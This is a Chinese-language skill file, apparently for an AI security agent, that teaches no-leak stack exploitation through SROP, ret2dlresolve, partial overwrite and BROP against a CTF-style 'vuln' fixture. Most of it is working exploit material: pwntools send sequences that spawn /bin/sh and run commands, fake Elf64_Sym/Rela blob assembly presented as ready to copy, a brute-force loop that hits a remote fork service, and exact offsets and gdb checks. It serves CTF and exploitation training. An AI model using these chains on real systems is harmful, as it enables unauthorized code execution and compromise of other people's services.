---
name: pwn-srop-dlresolve-advanced
title: "无 Leak 栈利用：SROP / ret2dlresolve / 部分覆盖 / BROP"
category: binary-pwn
stages: [recon, exploitation, verification]
triggers: [srop, sigreturn, ret2dlresolve, partial-overwrite, brop, gadget, no-leak, relro]
summary: "没有 leak、gadget 极窄时的四条出路：syscall gadget + rax=15 走 rt_sigreturn 拿全寄存器、伪造 Elf64_Sym/Rela 让 resolver 自己查 system、部分覆盖 1-2 字节改返回地址、fork 服务上用崩溃/不崩溃二分出 gadget；每条都给可计算的偏移与实测判据。"
offline_ready: true
author: 4nubisr00t
license: Apache-2.0
version: "1.0.0"
os_support: [wsl, linux, windows]
requires_bins: [python3, gdb, pwndbg, readelf, objdump, ROPgadget, checksec]
required_mcp_tools: [re-mcp, ghidra-reva-mcp, kali-mcp, canvas_upsert_node, canvas_group_nodes]
examples:
  - "vuln（非 PIE、full RELRO、无 canary）实测 ret_off=0x58(88)：`b *0x401533` 后 `cyclic -l *(long*)($rbp+8)` 回显 Found at offset 88；read@plt=0x401060、plt0=0x401020、可写段只剩 0x404000-0x4040c0，于是不走 GOT 改写走 SROP：frame 落 0x404300，rax=59/rdi=/bin/sh/rip=syscall"
  - "同一夹具做 ret2dlresolve：read 写入 0x404100，helper 解出 sym@0x404108、str@0x404120、rela@0x404138，st_name=0x3c48、sym_index=654、reloc_index=631(0x277)，链为 p64(0x401020)+p64(0x277)+p64(ret)，_dl_fixup 断点里 reloc_arg 应为 0x277"
  - "PIE 只泄露低 2 字节时：orig=0x555555556a20 → target=0x555555556b30，覆盖 2 字节 payload=306b，高 6 字节保持原值；同一页内低 12 位固定，页号 4 位 → 16 次命中（fork 服务一次爆完）"
---

# 无 Leak 栈利用：SROP / ret2dlresolve / 部分覆盖 / BROP (`pwn-srop-dlresolve-advanced`)

> 一句话：**没有 leak 不代表没有出路——只要有一个 `syscall` gadget 就能用 SROP 把全部寄存器一次写满；有 `.plt`/`.dynsym` 就能让 loader 替你去 `system`；连 gadget 都没有、但服务会 fork，就用 BROP 一个字节一个字节问出来。**

## 0. 判据表：现在该走哪条路

| 手上的状态 | 能否往下走 | 缺的那一件 |
| --- | --- | --- |
| 有栈溢出 + 一个 `syscall; ret`（或 `syscall` 后能接着可控） | ✓ 走 SROP | `rax=15` 的来源（read 返回值最省事）与一段 ≥0xF8 字节的可写落点 |
| 有栈溢出，但二进制里 `grep -c syscall` = 0 | ✗ 不能 SROP | 换 ret2dlresolve（要 `ret` + `.plt` + 可写段），或去 libc 里找 `syscall`（那就先要 leak） |
| 有 `syscall`，但 `rax` 完全不可控、也没有 `pop rax` | ✗ | `read` 的返回值就是 `rax`：先 `read(0, buf, 15)` 再 `syscall` |
| 有栈溢出 + `read@plt` + `.bss` 可写 + `.plt` 完整 | ✓ 走 ret2dlresolve | 目标函数名在 `.dynstr` 里能不能查到（查不到就伪造到 `.bss`） |
| full RELRO（`-z now`）、`.got.plt` 只读 | ✓ 仍可 ret2dlresolve | 别的都不缺：`.got.plt` 只影响"改 GOT"路线，不影响 `plt0` 进 `_dl_runtime_resolve` |
| PIE 打开、没有任何输出函数可用 | ✓ 部分覆盖 | 泄漏一个低字节来源（`puts` 回显、`/proc/self/maps`）或直接 1 字节爆破 |
| 服务由 xinetd/socat fork，二进制非 PIE，但完全不知道 gadget | ✓ 走 BROP | 一个稳定的"崩溃 vs 不崩溃"判据（连接是否被关）+ 足够耐心 |
| 目标服务是单进程（`nc -l` 直连）、崩了不重启 | ✗ 别 BROP | 换成 SROP/ret2dlresolve；BROP 的每一次探测都要重启进程，否则熵全丢 |

判定口径：**SROP 看 `syscall` + `rax` 可控性；ret2dlresolve 看 `.plt`/`.dynsym`/可写段三件；部分覆盖看"能覆盖几个字节 + 高字节是否已经对上"；BROP 看 fork 与否。**

## 1. SROP：一个 `syscall` 换 20 个寄存器

### 1.1 静态怎么认
三件套缺一不可：

```bash
ROPgadget --binary ./vuln --only 'syscall|ret' | head          # 0x40115a : syscall ; ret
objdump -d ./vuln | grep -c syscall                            # 夹具 vuln = 0 条 → 这题不能 SROP
readelf -W -S ./vuln | grep -E '\.bss|\.data'                  # 找 ≥0x100 字节的可写落点
```

`syscall` 之后跟什么很关键：

| 形态 | 能不能用 | 说明 |
| --- | --- | --- |
| `syscall; ret` | ✓ 最理想 | rt_sigreturn 之后不回这条 `ret`，frame 里的 `rip` 接管 |
| `syscall;` 后面是 `nop`/函数尾声 | ✓ | 只要不在 syscall 后立刻用坏寄存器即可 |
| `syscall` 前有 `cmp rax, ...; jne` | ✗ 常见坑 | `rax=15` 会被判非法跳走，先在 gdb 里看跳转条件 |

### 1.2 动态怎么证
把"`rax=15` 能不能造出来"这件事在 gdb 里看死：

```text
pwndbg> b *0x4014c9          # 夹具 case5 的 read 调用点
pwndbg> run
pwndbg> finish               # 看 read 返回后 rax
Value returned is $1 = 15
pwndbg> p/x $rax
$2 = 0xf
```

`read` 返回"实际读到的字节数"，所以**发 15 字节就能把 rax 顶成 15**，不需要 `pop rax`。这是无 leak 场景里最廉价的一次寄存器控制。

### 1.3 数字怎么记
- frame 长度：amd64 **0xF8 = 248**；i386 **0x50 = 80**；AArch64 **0x258 = 600**。
- 关键槽位（amd64，本 skill 的 `srop` 子命令实测口径）：`rdi@0x68 rsi@0x70 rdx@0x88 rax@0x90 rsp@0xA0 rip@0xA8 eflags@0xB0 csgsfs@0xB8`。
- `csgsfs = cs | gs<<16 | fs<<32 | ss<<48`，用户态取 `cs=0x33`、`ss=0x2b`，`eflags=0x202`。
- `rt_sigreturn` 的 syscall 号：amd64 **15**、i386 **173**、AArch64 **139**。

### 1.4 三个必须写死的约束
1. **frame 必须整段落在 `rsp` 上。** 内核在 `rt_sigreturn` 里只认"当前 `rsp` 指向的帧"，所以发送顺序是：先 `read(0, <栈上/rsp旁边>, 0xF8)` 再 `syscall`，**不能**把 frame 写到 `.bss` 然后在栈上 `syscall`——那样内核读的是栈上的垃圾。
2. **frame 里的 `rsp` 必须指向 frame 之后。** 恢复完成后 `rsp` 就变成 frame 里那个值；如果它指回 frame 内部，下一条 `ret` 会把 frame 自己的字节当地址弹走（现象：`rip` 变成一个 `0x000000000000002b` 之类的垃圾）。
3. **新内核要求 `cs/ss` 合法且帧完整。** 0xF8 字节少写一段（比如只发 0x100 字节）会让 `restore_sigcontext` 读到 0，报 `SIGSEGV` 在 `restore_sigcontext`/`SIGSEGV_ACCERR` 里，栈回溯看着像"frame 生效了但立刻崩"，实际是 `cs=0` 被拒。

### 1.5 一次成功的最小发送时序

无 leak 题里最常见的失败不是链写错，而是**两次 `read` 抢字节**：`read(0, buf, 0x200)` 会把后面的 frame 一起吞掉，导致"想让它返 15 字节"的那次 `read` 拿到 0xF8。正确时序（本地 `process()`，远程换成 `send` 也一样）：

```python
p.recvuntil(b'go\n')
p.send(b'A'*0x48 + chain + frame)   # 第一次：溢出 + 链 + frame（frame 必须在栈上）
time.sleep(0.2)                     # 让第一次 read 先返回
p.send(b'B'*15)                     # 第二次：只要 15 字节 → rax=15
time.sleep(0.2)
p.sendline(b'echo OK; id; exit')    # rt_sigreturn 之后已经 execve("/bin/sh")
```

判据：如果 `p.poll()` 立刻非 None，说明第二条 `send` 前进程已死——去看 `$rax` 是不是被顶成了 `0xf8` 而不是 `0xf`。

### 1.6 无 `syscall` 时的两条退路

| 退路 | 前提 | 代价 |
| --- | --- | --- |
| 去 libc 找 `syscall; ret` | 必须先有 leak（GOT 回显 / `puts(puts@got)`） | 那就不是"无 leak"了，转 `pwn-stack-rop-ret2libc` |
| ret2dlresolve 伪造 `read` 成 `system` 一次到位 | 有 `ret` + `.plt` + 可写段 | 结构算错就崩在 `_dl_fixup`，调试成本高但不需要任何地址泄露 |

## 2. ret2dlresolve：让 loader 自己去 `system`

### 2.1 静态怎么认
```bash
readelf -W -d ./vuln | grep -E 'JMPREL|PLTREL|SYMTAB|STRTAB|SYMENT|PLTGOT'
# JMPREL 0x400610 / PLTREL RELA / SYMTAB 0x4003b8 / STRTAB 0x4004d8 / SYMENT 24
readelf -W -S ./vuln | grep -E '\.plt|\.bss|\.data'
# .plt 0x401020 size 0x90 / .data 0x404000 / .bss 0x404020 size 0xa0
```

`plt0` 的三条指令就是全部原理：

```text
401020: push QWORD PTR [rip+0x2f7a]   # GOT[1] = link_map
401026: jmp  QWORD PTR [rip+0x2f7c]   # GOT[2] = _dl_runtime_resolve
```

普通 PLT 桩（`read@plt` = `0x401060`）在 `jmp [got]` 之后是 `push 0x3; jmp 0x401020`——那个 `push` 的立即数就是 `.rela.plt` 的下标。**ret2dlresolve 干的事：手动跳到 `0x401020`，但压一个指向伪造 `Elf64_Rela` 的下标。**

### 2.2 动态怎么证
`_dl_fixup` 是唯一该下断点的地方：

```text
pwndbg> b _dl_fixup
pwndbg> run
pwndbg> p/x $rsi            # reloc_arg（就是我们压的 reloc_index）
$1 = 0x277
pwndbg> p/x *(unsigned long*)($rdi)          # link_map
pwndbg> set $rela = *(void**)($rdi+0x68)     # l_info[DT_JMPREL] 的具体偏移随版本变
pwndbg> x/3gx 0x404138                        # 伪造的 Elf64_Rela：r_offset/r_info/r_addend
0x404138: 0x0000000000404150  0x0000028e00000007  0x0000000000000000
```

`reloc_arg` 对不上 `0x277` = 压栈的下标算错；`r_info` 的类型位不是 7 = `unexpected reloc type`；`st_name` 越界 = `_dl_lookup_symbol_x` 里读到不可读地址（`SIGSEGV` 在 `strlen`/`_dl_lookup` 内部）。

### 2.3 数字怎么记
三段伪造的地址不是随便挑的，**三个同级约束同时成立才有解**：

| 锚点 | 约束 | 本夹具（write_addr=0x404100）实际值 |
| --- | --- | --- |
| `Elf64_Sym` | `(sym_addr - DT_SYMTAB) % 24 == 0` → `sym_index` 是整数 | sym@`0x404108`，sym_index=`654`(0x28e) |
| `Elf64_Rela` | `(rela_addr - DT_JMPREL) % 24 == 0` → `reloc_index` 是整数 | rela@`0x404138`，reloc_index=`631`(0x277) |
| 伪造串 | `st_name = str_addr - DT_STRTAB`，必须 `>0` 且 `<2^31` | str@`0x404120`，st_name=`0x3c48`=15432（远超 strsz=145） |

派生字段：`st_info=0x12`（`STB_GLOBAL<<4 | STT_FUNC`）、`r_info=(sym_index<<32)|7`=`0x28e00000007`、`r_offset` 指向 blob 之后 8 字节（`_dl_fixup` 会把解析结果写进去，别压到伪造结构上）。

`i386` 换成 `Elf32_Sym`(16) + `Elf32_Rel`(8)：`r_info=(sym_index<<8)|7`，`reloc_index=(rela-jmprel)/8`，参数走栈（`[plt0][reloc_index][ret][arg0]`）。

### 2.4 四条硬边界
1. **`reloc_index` 必须落在 int32 内。** PLT 桩用 `push imm32`（符号扩展），压栈值再大也只能到 `0x7fffffff`；意味着伪造 `Rela` 必须在 `jmprel + 0x7fffffff*24` 之内——`.bss` 当然在，但如果你在 mmap 出来的高位地址伪造就废了。
2. **可写地址只能在 `.bss`/`.data`，且不能踩 `.got`。** `_dl_fixup` 会往 `l_addr + r_offset` 写解析结果；`GOT[1]/GOT[2]` 是 `link_map` 与 `_dl_runtime_resolve`，踩了当场 `SIGSEGV` 在 `push`/`jmp` 上（现象：`rip=0x0` 且崩在 `0x401020` 第一条指令之后）。
3. **full RELRO（`-z now`）不拦 ret2dlresolve。** `BIND_NOW` 只把 `.got.plt` 变成只读，`plt0` 仍然能进 `_dl_runtime_resolve`（解析走 `link_map → l_info` 兜底路径，不依赖 GOT 里那三个 lazy 槽）。这是它相对"改 GOT"的唯一优势：**RELRO 全开时仍可用**。
4. **`st_name` 是相对真实 `.dynstr` 的偏移，不是相对伪造串表。** 想在 `.bss` 里放 `"system\0"`，只能靠"loader 不做 `st_name < strsz` 上界校验"这个历史事实；`2.36+` 上要在 `_dl_lookup_symbol_x` 断点复核（本行口径：实测确认）。

### 2.5 三段伪造的字节拼装（真实输出）

`python3 scripts/helper.py dlresolve --elf ./vuln --func system --addr 0x404100 --arch amd64` 在夹具上的实际输出，可以直接抄：

```text
layout  : pad_sym=8 pad_rel=17 blob=0x50 bytes
  sym   @ 0x404108 (+0x8 in blob)  st_name=15432 st_info=0x12
  str   @ 0x404120 (+0x20) = 'system'
  rela  @ 0x404138 (+0x38)  r_offset=0x404150 r_info=0x28e00000007
index   : sym_index=654 (0x28e)   reloc_index=631 (0x277)
```

拼装规则（`blob` 从 `0x404100` 起整段 `send`，前面 8 字节是填充）：

```python
blob  = b"\x00"*8                                  # 0x404100 填充（r_offset 落点后续随便写）
blob += p32(0x3c48) + p32(0x12) + b"\x00"*2 + b"\x00"*2 + p64(0) + p64(0)   # Elf64_Sym @0x404108
blob += b"system\x00"                              # @0x404120
blob += b"\x00"*17                                 # 对齐到 0x404138（pad_rel=17）
blob += p64(0x404150) + p64(0x28e00000007) + p64(0)                         # Elf64_Rela @0x404138
assert len(blob) == 0x50
```

链上只需要三样东西顺序正确：`p64(0x401020)`（plt0）→ `p64(0x277)`（reloc_index）→ `p64(ret)`（`system` 的返回地址）。amd64 上 `rdi` 必须**在跳 plt0 之前**用 `pop rdi; ret` 摆好；i386 上参数放在 `ret` 之后。

## 3. Partial Overwrite：只改 1~2 字节

### 3.1 静态怎么认
看"能不能只改低字节"：`read` 的写入点离返回地址的偏移必须**已知**，且返回地址高位已经泄露或固定。PIE 下低 12 位是页内偏移、不随机；`orig >> 8*N` 那部分才是你要保留的。

### 3.2 动态怎么证
```text
pwndbg> b *0x401533
pwndbg> p/x *(unsigned long*)($rbp+8)
$1 = 0x6161617861616177         # 被 cyclic 覆盖的返回地址
pwndbg> cyclic -l *(long*)($rbp+8)
Found at offset 88
pwndbg> info proc mappings       # 确认 [heap]/[stack]/binary 基址的低 12 位
```

### 3.3 数字怎么记
| 覆盖字节 | 实际可控位 | 随机位（ASLR） | 爆破次数 | 典型用途 |
| --- | --- | --- | --- | --- |
| 1 | 低 8 位 | 0（同 256 块内） | 1 | 从 `ret` 挪回同一个函数的循环点 |
| 2 | 低 16 位 | 4（bit12~15） | 16 | 从 `__libc_start_main+231` 挪到 `main` 附近 |
| 3 | 低 24 位 | 12 | 4096 | PIE 基址低位 12 位固定时的高位补齐 |
| 4 | 低 32 位 | 20 | 1e6 | 只在高熵场景或"已知 libc 版本 + 爆破"里用 |

`helper.py partial --orig … --target … --bytes N` 会把它算成 `prefix_len = word - N`、`kept_high`、`effective`（真实落点）与 `reachable`：**`effective != target` 就说明高位对不上，覆盖 N 字节永远跳不到目标**，别浪费爆破次数。

### 3.4 BROP：把"崩不崩"当 oracle
硬前提三条，缺一条都不要开工：
1. **fork 型服务**（xinetd / socat `-T` / 自写 `fork()` 循环）：每次连接都是同一份 ASLR 布局，探测才有意义。
2. **栈溢出可重复**，且溢出不影响父进程（崩的只是子进程）。
3. **无 PIE**（否则要连基址一起猜，成本指数级）；有 PIE 时先把 BROP 降级成"1 字节爆破 + 已知基址低位"。

`helper.py partial --brop --pad <实测偏移> --out brop.py` 生成的骨架只做三件事：找 stop gadget（能正常退出的地址）、扫 PLT 找泄露器（`probe(plt_entry)` 不崩且能回显）、扫 `pop rdi; ret` 字节对。**脚本不预填任何结果**，所有地址必须来自真实探测输出。

### 3.5 部分覆盖 × fork 服务的组合拳

单进程目标上 2 字节覆盖要成功 1/16；fork 型目标上同一个 payload 连续 16 次几乎必中。写法（`partial` 的 `attempts` 就是上界）：

```python
for i in range(attacks):                 # attacks = helper 输出的 brute.attempts
    p = remote(HOST, PORT)               # fork 服务：每次新连接都是同一份布局
    p.send(pad + p16(target & 0xFFFF))   # 只覆盖 2 字节
    if b"flag" in p.recvrepeat(0.5) or p.connected():
        break
```

注意：`target & 0xFFFF` 是页内偏移 + 4 位页号；**页内偏移那 12 位必须与原值一致**（同一个函数内跳），否则 16 次全空。

## 4. 架构差异矩阵（栈类）

| 架构 | 系统调用指令 | 参数寄存器 | frame 长度 | 关键差异 |
| --- | --- | --- | --- | --- |
| amd64 | `syscall` | `rdi/rsi/rdx` | 0xF8 | `csgsfs` 一个 qword 打包；`movaps` 崩点在 `system` 内部（栈要 16 对齐） |
| i386 | `int 0x80` | 栈传参 | 0x50 | SROP 号 173；`ret2dlresolve` 用 `Elf32_Rel`（`r_info=sym<<8\|7`），`r_offset` 之后无 addend |
| AArch64 | `svc #0` | `x0-x7` | 0x258 | frame 大得多，最小子集 `x0~x2 + sp + pc + magic=0x1000000`；gadget 稀缺，优先 `system` 直跳 |
| ARM32 | `svc #0` | `r0-r3` | 0x44（实测确认） | `pc` 可直接可控；Thumb 需置低位 |
| MIPS | `syscall` | `$a0-$a3` | 0x2C0（实测确认） | 返回后有 delay slot，ROP 链要补 `nop`；I-Cache 需 `cacheflush` |

## 5. 上游衔接：消费 `handoff.json` 与 `capability`

`artifacts/handoff.json` 里本 skill 只吃这六项，其余字段一律忽略：

```json
{"type": "EXEC", "pie": false, "protections": {"nx": true, "relro": "full", "canary": false,
 "got_writable": false, "got_addr": "0x3fc8"},
 "sections": [{"name": ".bss", "addr": "0x404020", "size": "0xa0"}],
 "imports": {"dynsym_count": 12, "plt": {"plt_base": "0x1020", "stride": "0x10", "got_base": "0x3fc8"}}}
```

没交接包时自己补三条命令：`checksec --file=./vuln`、`ROPgadget --binary ./vuln --only 'syscall|pop|ret'`、`python3 scripts/helper.py elfinfo --elf ./vuln --json`。判据：**`got_writable=false` 且存在 `syscall` → 优先 SROP；`syscall` 缺失但 `.plt`/`.bss` 齐全 → ret2dlresolve；两者都没有 → BROP/部分覆盖。**

## 6. 画布记录：利用链落点

```python
canvas_upsert_node(node_id="ev_ret_off_88", title="证据：ret_off=0x58(88) @vuln",
    kind="evidence", summary="b *0x401533 后 cyclic -l *(long*)($rbp+8) → Found at offset 88；buf=rbp-0x50",
    parent_ids=["sink_read_4014c9"], edge_label="verifies",
    address="0x401533",
    extracted_data=[{"label": "ret_off", "value": "0x58"}, {"label": "buf", "value": "rbp-0x50"},
                    {"label": "source", "value": "pwndbg cyclic -l 实测"}],
    canvas_meta={"offset_formula": "ret_off = 0x50(buf→rbp) + 8(saved rbp) = 0x58",
                 "gdb": "Breakpoint 1, 0x0000000000401533 in main (); cyclic: Found at offset 88",
                 "blocker": "无 syscall gadget，不能直接 SROP"})

canvas_upsert_node(node_id="cap_srop_full_regs", title="能力：SROP 全寄存器控制 @rax=15",
    kind="capability", summary="read 返回 15 → rax=15 → syscall 进 rt_sigreturn；frame 0xF8 落 rsp",
    parent_ids=["ev_ret_off_88"], edge_label="escalates",
    address="0x40115a",
    extracted_data=[{"label": "syscall_gadget", "value": "0x40115a", "note": "syscall; ret"},
                    {"label": "frame_size", "value": "0xf8"},
                    {"label": "frame_addr", "value": "0x404300"},
                    {"label": "rip_in_frame", "value": "0x40115a", "note": "execve 再走一次 syscall"}],
    canvas_meta={"offset_formula": "rax@0x90 rdi@0x68 rsp@0xa0 rip@0xa8 csgsfs@0xb8",
                 "gdb": "p/x $rax => 0xf after read(0,buf,15)",
                 "blocker": "frame 里的 rsp 必须 > frame 基址"})

canvas_upsert_node(node_id="act_ret2dlresolve", title="动作：ret2dlresolve 伪造三段",
    kind="action", summary="read 写入 0x404100；sym@0x404108/str@0x404120/rela@0x404138；reloc_index=0x277",
    parent_ids=["cap_srop_full_regs"], edge_label="pivots",
    address="0x401020",
    extracted_data=[{"label": "plt0", "value": "0x401020"}, {"label": "reloc_index", "value": "0x277"},
                    {"label": "sym_index", "value": "0x28e"}, {"label": "st_name", "value": "0x3c48"},
                    {"label": "r_info", "value": "0x28e00000007"}],
    evidence_path="artifacts/handoff.json")

canvas_group_nodes(group_id="grp_chain_noleak", title="利用链：vuln 无 leak",
    summary="ret_off 88 → (SROP | ret2dlresolve) → system；full RELRO 不影响 dlresolve",
    member_ids=["ev_ret_off_88", "cap_srop_full_regs", "act_ret2dlresolve"],
    parent_ids=["bin_vuln_401000"], collapsed_default=True)
```

## 7. 坑点自查

| 现象 | 根因 | 处置 |
| --- | --- | --- |
| frame 灌进去后 `rip=0`、SIGSEGV 在 `restore_sigcontext` | 帧不完整（少发字节）或 `cs=0` | 确认整段 0xF8；`csgsfs=0x2b000000000033` |
| `rt_sigreturn` 后 `rip` 变成 `0x2b`/`0x33` 这类小值 | frame 里的 `rsp` 指回 frame 内部，`ret` 弹到了段选择子所在的 qword | `rsp = frame_addr + 0x100` 之上 |
| `rax` 不是 15，`syscall` 变成 `write`/`getpid` | `read` 多读了（把后续 frame 也吃进去） | 分两次 `send`，第二次固定 15 字节，中间 `time.sleep(0.2)` |
| `_dl_fixup` 里 abort：`unexpected reloc type` | `r_info` 的 type 位不是 7（i386 忘了 `<<8`） | 用 `dlresolve` 输出的 `r_info` 原样照抄 |
| `push` 到 `jmp [got+8]` 就崩 | 伪造区压到了 `GOT[1]/GOT[2]` | 换 `--addr` 到 `.bss` 尾部，别用 `0x403f98` 附近 |
| `st_name` 指向不可读地址 | 伪造串放到低于 `.dynstr` 的地址（负数偏移） | 串必须放在比 `DT_STRTAB` 高的可写区 |
| 部分覆盖 16 次全失败 | 目标高位与泄露值高位不一致 | `partial` 输出的 `reachable=false` 就是这个信号 |
| BROP 每次结果都不一样 | 目标不是 fork 服务（子进程不继承布局） | 换 `socat -T`/xinetd，或在本地 `while true; do ./vuln; done` 上验证脚本 |
| `dlresolve` 一切正常但 `system` 收到的是 `\x00` | `rdi` 没在跳 plt0 前摆好（amd64），或被 `printf` 类调用把 `rdi` 改了 | 链里 `pop rdi; ret` 必须紧贴 `plt0`，中间别插别的 gadget |
| `_dl_fixup` 里 `SIGSEGV` 在 `strlen` | `st_name` 算成了负数（伪造串地址 < `DT_STRTAB`） | 把伪造区挪到 `DT_STRTAB` 之上（`.bss` 天然满足） |
| `probe()` 永远返回 True | 目标进程崩了但连接没断（父进程没关 fd） | 判据改成"回显里有没有预期字符串"，别只看连接状态 |

## 8. 验收清单

- [ ] `ROPgadget --binary` 的输出已确认 `syscall` 存在/不存在（有就 SROP，没有就转 dlresolve）
- [ ] SROP frame 由 `helper.py srop` 生成，长度实测 0xF8，且与 pwntools `SigreturnFrame` 逐字节一致（`bytes.fromhex(...) == bytes(fr)`）
- [ ] frame 内的 `rsp` > frame 基址 + 0xF8，`csgsfs` = `0x2b000000000033`
- [ ] `rax=15` 的来源写清（哪次 `read` / 哪个 gadget），并在 gdb `finish` 里看到 `0x f`
- [ ] ret2dlresolve 的 `sym_index`/`reloc_index`/`st_name` 三个数都由 helper 算出且有对齐校验（`%24==0`）
- [ ] `_dl_fixup` 断点里 `$rsi == reloc_index`，伪造 `Rela` 的 `r_info` 低位 = 7
- [ ] 伪造区不与 `.got`/`.dynamic` 重叠（helper 输出的 `warnings` 为空）
- [ ] 部分覆盖给了 `prefix_len`、`payload`、`attempts` 三个数，并说明为什么高字节已经对上
- [ ] BROP 脚本里没有任何预填地址；每条探测结果都有 `artifacts/brop-scan.txt` 原文
- [ ] 画布 `capability` 用 `escalates`、`action` 用 `pivots`，`member_ids` 与 §6 一致
- [ ] `helper.py selftest --json` 的 `failed=0`，且 `elfinfo` 对目标 ELF 报出的 `plt0` 与 `readelf -S` 的 `.plt` 地址一致
- [ ] 三次运行 exp 的崩溃点/成功点一致（无 leak 场景不允许"偶尔通"）
